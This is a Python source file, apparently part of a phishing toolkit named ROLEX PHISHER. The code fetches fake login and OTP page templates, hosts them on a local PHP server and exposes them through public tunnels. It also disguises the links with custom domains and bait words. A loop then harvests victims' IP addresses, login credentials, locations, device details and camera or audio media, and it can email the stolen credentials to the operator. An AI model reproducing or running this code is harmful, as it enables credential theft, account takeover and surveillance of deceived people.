    print(f"\n{green}[{white}0{green}]{yellow} Exit                     {green}[{white}x{green}]{yellow} Main Menu       \n")
    inp = input(f"\n{ask}Choose your option: {green}")
    if inp == "0":
        pexit()
    else:
        return

def masking(url):
    cust = "n"
    if cust in ["", "n", "N", "no"]:
        return
    if cust == "help":
        print(curl_help)
    if (shortened := shortener1(url)) != "":
        pass
    elif (shortened := shortener2(url)) != "":
        pass
    elif (shortened := shortener3(url)) != "":
        pass
    else:
        kurl = kshrten(url)
        if (shortened := shortener1(kurl)) != "":
            pass
        elif (shortened := shortener2(kurl)) != "":
            pass
        elif (shortened := shortener3(kurl)) != "":
            pass
        else:
            sprint(f"\n{error}Service not available!")
            waiter()
    short = shortened.replace("http://", "").replace("https://", "")
    domain = input(f"\n{ask}Enter custom domain(Example: google.com > ")
    if domain == "":
        sprint(f"\n{error}No domain!")
        domain = "https://"
    else:
        domain = "https://" + sub("([/%+&?={} ])", ".", sub("https?://", "", domain))
    bait = input(f"\n{ask}Enter bait words with hyphen (Example: free-money) > ")
    if bait == "":
        sprint(f"\n{error}No bait word!")
        if domain != "https://":
            bait = "@"
    else:
        if domain != "https://":
            bait = "-" + sub("([/%+&?={} ])", "-", bait) + "@"
        else:
            bait = sub("([/%+&?={} ])", "-", bait) + "@"
    final = domain + bait + short
    print()
    if kshrt:
        kshrt_title = "[bold green]Kshrt[/]"
        kshrt_text = f"[cyan]URL[/] [blue]:[/] [yellow]{kurl}[/]"
        cprint(Panel(kshrt_text, title=kshrt_title, title_align="left", border_style="green"))
    title = "[bold green]Custom[/]"
    text = f"[cyan]URL[/] [green]:[/] [yellow]{final}[/]"
    cprint(Panel(text, title=title, title_align="left", border_style="green"))

def updater():
    if not internet():
        return

def requirements():
    global termux, cf_command, lx_command, slim_command, is_mail_ok, email, password, receiver
    for retry in range(2):
        try:
            if not isdir(default_dir):
                mkdir(default_dir)
            if termux:
                if not isfile(saved_file):
                    mknod(saved_file)
                with open(saved_file) as checkfile:
                    data = checkfile.read()
            break
        except (PermissionError, OSError):
            if termux:
                shell("termux-setup-storage")
        except Exception as e:
            print(f"{error}{str(e)}")
        if termux and retry == 1:
            print(f"\n{error}You haven't allowed storage permission for termux. Closing ROLEX PHISHER!\n")
            sleep(2)
            pexit()

    auto_install_packages()
    killer()
    osinfo = uname()
    platform = osinfo.system.lower()
    architecture = osinfo.machine
    iscloudflared = isfile(f"{tunneler_dir}/cloudflared")
    isloclx = isfile(f"{tunneler_dir}/loclx")
    isslim = isfile(f"{tunneler_dir}/slim")
    delete("cloudflared.tgz", "cloudflared", "loclx.zip")
    if internet():
        if "linux" in platform or "android" in platform:
            if "arm64" in architecture or "aarch64" in architecture:
                if not iscloudflared:
                    download("https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-arm64", f"{tunneler_dir}/cloudflared")
                if not isslim:
                    download("https://github.com/kamranahmedse/slim/releases/download/0.8.0/slim_0.8.0_linux_arm64.tar.gz", "slim.tgz")
                if not isloclx:
                    download("https://github.com/KasRoudra2/maxfiles/releases/download/tunnelers/loclx-linux-arm64.zip", "loclx.zip")
            elif "arm" in architecture:
                if not iscloudflared:
                    download("https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-arm", f"{tunneler_dir}/cloudflared")
                if not isloclx:
                    download("https://github.com/KasRoudra2/maxfiles/releases/download/tunnelers/loclx-linux-arm.zip", "loclx.zip")
            elif "x86_64" in architecture or "amd64" in architecture:
                if not iscloudflared:
                    download("https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64", f"{tunneler_dir}/cloudflared")
                if not isslim:
                    download("https://github.com/kamranahmedse/slim/releases/download/0.8.0/slim_0.8.0_linux_amd64.tar.gz", "slim.tgz")
                if not isloclx:
                    download("https://github.com/KasRoudra2/maxfiles/releases/download/tunnelers/loclx-linux-amd64.zip", "loclx.zip")
            else:
                if not iscloudflared:
                    download("https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-386", f"{tunneler_dir}/cloudflared")
                if not isloclx:
                    download("https://github.com/KasRoudra2/maxfiles/releases/download/tunnelers/loclx-linux-386.zip", "loclx.zip")
        elif "darwin" in platform:
            if "x86_64" in architecture or "amd64" in architecture:
                if not iscloudflared:
                    download("https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-darwin-amd64.tgz", "cloudflared.tgz")
                    extract("cloudflared.tgz", f"{tunneler_dir}")
                if not isslim:
                    download("https://github.com/kamranahmedse/slim/releases/download/0.8.0/slim_0.8.0_darwin_amd64.tar.gz", "slim.tgz")
                if not isloclx:
                    download("https://github.com/KasRoudra2/maxfiles/releases/download/tunnelers/loclx-darwin-amd64.zip", "loclx.zip")
        if isfile("loclx.zip"):
            extract("loclx.zip", f"{tunneler_dir}")
            remove("loclx.zip")
        if isfile("slim.tgz"):
            extract("slim.tgz", f"{tunneler_dir}")
            remove("slim.tgz")
        for tunneler in tunnelers:
            if isfile(f"{tunneler_dir}/{tunneler}"):
                shell(f"chmod +x $HOME/.tunneler/{tunneler}")
    for process in processes:
        if is_running(process):
            print(f"\n{error}Previous {process} still running! Please restart terminal and try again{nc}")
            pexit()
    if is_installed("cloudflared"):
        cf_command = "cloudflared"
    if is_installed("loclx"):
        lx_command = "loclx"
    if is_installed("slim"):
        slim_command = "slim"
    if not isdir(sites_dir):
        if internet():
            print(f"\n{info2}Downloading website files....{nc}")
            shell(f"git clone {sites_repo} {sites_dir}")
    if mode != "test":
        lx_token()
        ssh_key()
        slim_setup()
    email_config = cat(email_file)
    if is_json(email_config):
        email_json = parse(email_config)
        email = email_json["email"]
        password = email_json["password"]
        receiver = email_json["receiver"]
        if "@gmail.com" in email:
            is_mail_ok = True
        else:
            print(f"\n{error}Only gmail with app password is allowed!{nc}")
            sleep(1)

def main_menu():
    global ptype, mode, troubleshoot
    shell("stty -echoctl")
    if update:
        updater()
    requirements()
    if troubleshoot in ts_commands:
        command = ts_commands[troubleshoot]
        shell(command)
        pexit()
    while True:
        tempdata = cat(templates_file)
        if is_json(tempdata):
            templates = parse(tempdata)
        else:
            sprint(f"\n{error}templates.json file is corrupted!")
            exit(1)
        names = list(templates.keys())
        choices = [str(i) for i in range(1, len(names)+1)]
        clear(lol=True)
        show_options(names)
        if ptype is not None:
            choice = ptype
        elif mode == "test":
            choice = default_type
        else:
            choice = input(f"{ask}Select one of the options > {green}")
        if choice != "0" and choice.startswith("0"):
            choice = choice.replace("0", "")
        if choice in choices:
            index = choices.index(choice)
            phishing_type = names[index]
            secondary_menu(templates[phishing_type], phishing_type)
        elif choice.lower() == "a":
            about()
        elif choice.lower() == "o":
            add_zip()
        elif choice.lower() == "s":
            saved()
        elif choice.lower() == "u":
            update_sites()
        elif choice.lower() == "m":
            # ─── FIX: redirect to YOUR channel ───
            bgtask(f"xdg-open '{CHANNEL_LINK}'")
            print(f"\n{info}Opening channel: {CHANNEL_LINK}{nc}")
            sleep(2)
        elif choice == "0":
            pexit()
        else:
            sprint(f"\n{error}Wrong input {bred}'{choice}'")
            ptype = None

def secondary_menu(sites, name):
    global mode, option, mask, redir_url
    customdir = None
    otp_folder = ""
    names = [site["name"] for site in sites]
    choices = [str(i) for i in range(1, len(sites)+1)]
    while True:
        clear(lol=True)
        if len(sites) > 1:
            show_options(names, is_main=False, is_login=True if name == "Login" else False)
        else:
            site = sites[0]
            folder = site["folder"]
            if "mask" in site:
                mask = site["mask"]
            if "redirect" in site:
                redir_url = site["redirect"]
            break
        if option is not None:
            choice = option
        elif mode == "test":
            choice = default_template
        else:
            choice = input(f"{ask}Select one of the options > {green}")
        if choice != "0" and choice.startswith("0"):
            choice = choice.replace("0", "")
        if choice in choices:
            site = sites[int(choice)-1]
            folder = site["folder"]
            if "otp_folder" in site:
                otp_folder = site["otp_folder"]
            if "mask" in site:
                mask = site["mask"]
            if "redirect" in site:
                redir_url = site["redirect"]
            if folder == "custom" and mask == "custom":
                customdir = customfol()
            if otp_folder != "":
                is_otp = input(f"\n{ask}Do you want OTP Page? [y/n] > {green}")
                if is_otp == "y":
                    folder = otp_folder
            break
        elif choice.lower() == "a":
            about()
        elif choice.lower() == "o":
            add_zip()
        elif choice.lower() == "s":
            saved()
        elif choice.lower() == "x":
            return
        elif choice == "0":
            pexit()
        else:
            sprint(f"\n{error}Wrong input {bred}\"{choice}\"")
            option = None
    if customdir is None:
        site = f"{sites_dir}/{folder}"
        if not isdir(site):
            if internet():
                delete("site.zip")
                download(f"https://github.com/meetsalmvn/files/raw/main/phishingsites/{folder}.zip", "site.zip")
                extract("site.zip", site)
                remove("site.zip")
        copy(site, site_dir)
        if name == "Login":
            set_login()
        if name == "Image":
            set_image()
        if name == "ClipBoard":
            set_redirect(redir_url, write=True)
        if name in ["Video", "Audio"]:
            set_duration()
        if name in ["Location", "IP Tracker", "Device"]:
            set_redirect(redir_url)
    server()

def server():
    global mode
    clear()
    if termux:
        sprint(f"\n{info}If you haven't enabled hotspot, please enable it!")
        sleep(2)
    sprint(f"\n{info2}Initializing PHP server at localhost:{port}....")
    for logfile in [php_file, cf_file, lx_file, slim_file, lhr_file, svo_file]:
        delete(logfile)
        if not isfile(logfile):
            try:
                mknod(logfile)
            except:
                sprint(f"\n{error}Your terminal lacks file/folder permission! Fix it or run me from docker!")
                pexit()
    php_log = open(php_file, "w")
    cf_log = open(cf_file, "w")
    lx_log = open(lx_file, "w")
    lhr_log = open(lhr_file, "w")
    svo_log = open(svo_file, "w")
    slim_log = open(slim_file, "w")
    bgtask(f"php -S {local_url}", stdout=php_log, stderr=php_log, cwd=site_dir)
    sleep(2)
    try:
        status_code = get(f"http://{local_url}").status_code
    except Exception as e:
        append(e, error_file)
        status_code = 400
    if status_code <= 400:
        sprint(f"\n{info}PHP Server has started successfully!")
    else:
        sprint(f"\n{error}PHP Error! Code: {status_code}")
        pexit()
    sprint(f"\n{info2}Initializing tunnelers at same address.....")
    arguments = ""
    if region is not None:
        arguments = f"--region {region}"
    if subdomain is not None:
        arguments = f"{arguments} --subdomain {subdomain}"
    bgtask(f"{cf_command} tunnel -url {local_url}", stdout=cf_log, stderr=cf_log)
    bgtask(f"{lx_command} tunnel --raw-mode http --https-redirect {arguments} -t {local_url}", stdout=lx_log, stderr=lx_log)
    if key:
        bgtask(f"ssh -R 80:{local_url} localhost.run -T -n", stdout=lhr_log, stderr=lhr_log)
    else:
        bgtask(f"ssh -R 80:{local_url} nokey@localhost.run -T -n", stdout=lhr_log, stderr=lhr_log)
    bgtask(f"ssh -R 80:{local_url} serveo.net -T -n", stdout=svo_log, stderr=svo_log)
    bgtask(f"{slim_command} share --port {port} {arguments}", stdout=slim_log, stderr=slim_log)
    sleep(10)
    cf_success = False
    for i in range(10):
        cf_url = grep("(https://[-0-9a-z.]{4,}.trycloudflare.com)", cf_file)
        if cf_url != "":
            cf_success = True
            break
        sleep(1)
    lx_success = False
    for i in range(10):
        lx_url = "https://" + grep("([-0-9a-z.]*.loclx.io)", lx_file)
        if lx_url != "https://":
            lx_success = True
            break
        sleep(1)
    lhr_success = False
    for i in range(10):
        lhr_url = grep("(https://[-0-9a-z.]*.lhr.(life|pro|rocks))", lhr_file)
        if lhr_url != "":
            lhr_success = True
            break
        sleep(1)
    svo_success = False
    for i in range(10):
        svo_url = grep("(https://[-0-9a-z.]*.serveousercontent.com)", svo_file)
        if svo_url != "":
            svo_success = True
            break
        sleep(1)
    slim_success = False
    for _ in range(10):
        slim_url = grep("(https://[-0-9a-z.]*.slim.show)", slim_file)
        if slim_url != "":
            slim_success = True
            break
        sleep(1)
    if cf_success or lx_success or lhr_success or svo_success or slim_success:
        if mode == "test":
            print(f"\n{info}URL generation has completed successfully!")
            print(f"\n{info}CloudFlared: {cf_success}, LocalXpose: {lx_success}, LocalHR: {lhr_success}, Serveo: {svo_success}, Slim: {slim_success}")
            pexit()
        sprint(f"\n{info}Your urls are given below : \n")
        if cf_success:
            url_manager(cf_url, "CloudFlared")
        if lx_success:
            url_manager(lx_url, "LocalXpose")
        if slim_success:
            url_manager(slim_url, "Slim")
        if lhr_success:
            url_manager(lhr_url, "LocalHostRun")
        if svo_success:
            url_manager(svo_url, "Serveo")
        if lx_success and tunneler.lower() in ["loclx", "lx"]:
            masking(lx_url)
        elif lhr_success and tunneler.lower() in ["localhostrun", "lhr"]:
            masking(lhr_url)
        elif cf_success and tunneler.lower() in ["cloudflared", "cf"]:
            masking(cf_url)
        elif slim_success and tunneler.lower() in ["slim", "slm"]:
            masking(slim_url)
        elif svo_success and tunneler.lower() in ["serveo", "svo"]:
            masking(svo_url)
        else:
            print(f"\n{error}URL masking not available for {tunneler}!{nc}")
    else:
        sprint(f"\n{error}Tunneling failed! Use your own tunneling service on port {port}!{nc}")
        if mode == "test":
            exit(1)
    waiter()

def waiter():
    global is_mail_ok
    delete(ip_file, cred_file, log_file)
    for file in get_media():
        remove(file)
    sprint(f"\n{info}{blue}Waiting for login info....{cyan}Press {red}Ctrl+C{cyan} to exit")
    try:
        while True:
            if isfile(ip_file):
                print(f"\n\n{success}{bgreen}Victim IP found!\n\007")
                show_file_data(ip_file)
                ipdata = cat(ip_file)
                append(ipdata, main_ip)
                append(ipdata.split("\n")[0], saved_file)
                print(f"\n{info2}Saved in {main_ip}")
                print(f"\n{info}{blue}Waiting for next.....{cyan}Press {red}Ctrl+C{cyan} to exit")
                remove(ip_file)
            if isfile(cred_file):
                print(f"\n\n{success}{bgreen}Victim login info found!\n\007")
                show_file_data(cred_file)
                userdata = cat(cred_file)
                if is_mail_ok:
                    send_mail(userdata)
                append(userdata, main_cred)
                append(userdata, saved_file)
                add_json(text2json(userdata), cred_json)
                print(f"\n{info2}Saved in {main_cred}")
                print(f"\n{info}{blue}Waiting for next.....{cyan}Press {red}Ctrl+C{cyan} to exit")
                remove(cred_file)
            if isfile(info_file):
                print(f"\n\n{success}{bgreen}Victim Info found!\n\007")
                show_file_data(info_file)
                info_data = cat(info_file)
                append(info_data, main_info)
                add_json(text2json(info_data), info_json)
                print(f"\n{info2}Saved in {main_info}")
                print(f"\n{info}{blue}Waiting for next.....{cyan}Press {red}Ctrl+C{cyan} to exit")
                remove(info_file)
            if isfile(location_file):
                print(f"\n\n{success}{bgreen}Victim Location found!\n\007")
                show_file_data(location_file)
                location_data = cat(location_file)
                append(location_data, main_location)
                add_json(text2json(location_data), location_json)
                print(f"\n{info2}Saved in {main_location}")
                print(f"\n{info}{blue}Waiting for next.....{cyan}Press {red}Ctrl+C{cyan} to exit")
                remove(location_file)
            if isfile(log_file):
                print(f"\n{success}{bgreen}Media file captured!\007")
                for file in get_media():
                    copy(file, directory)
                    remove(file)
                    print(f"\n{info2}{green}{basename(file)} {cyan}saved in {green}{directory}")
                print(f"\n{info}{blue}Waiting for next.....{cyan}Press {red}Ctrl+C{cyan} to exit")
                if not get_media():
                    remove(log_file)
            sleep(0.75)
    except KeyboardInterrupt:
        pexit()

def main():
    try:
        # matrix rain on startup
        matrix_rain(2.5)
        main_menu()
    except KeyboardInterrupt:
        pexit()
    except Exception as e:
        exception_handler(e)

if __name__ == '__main__':
    main()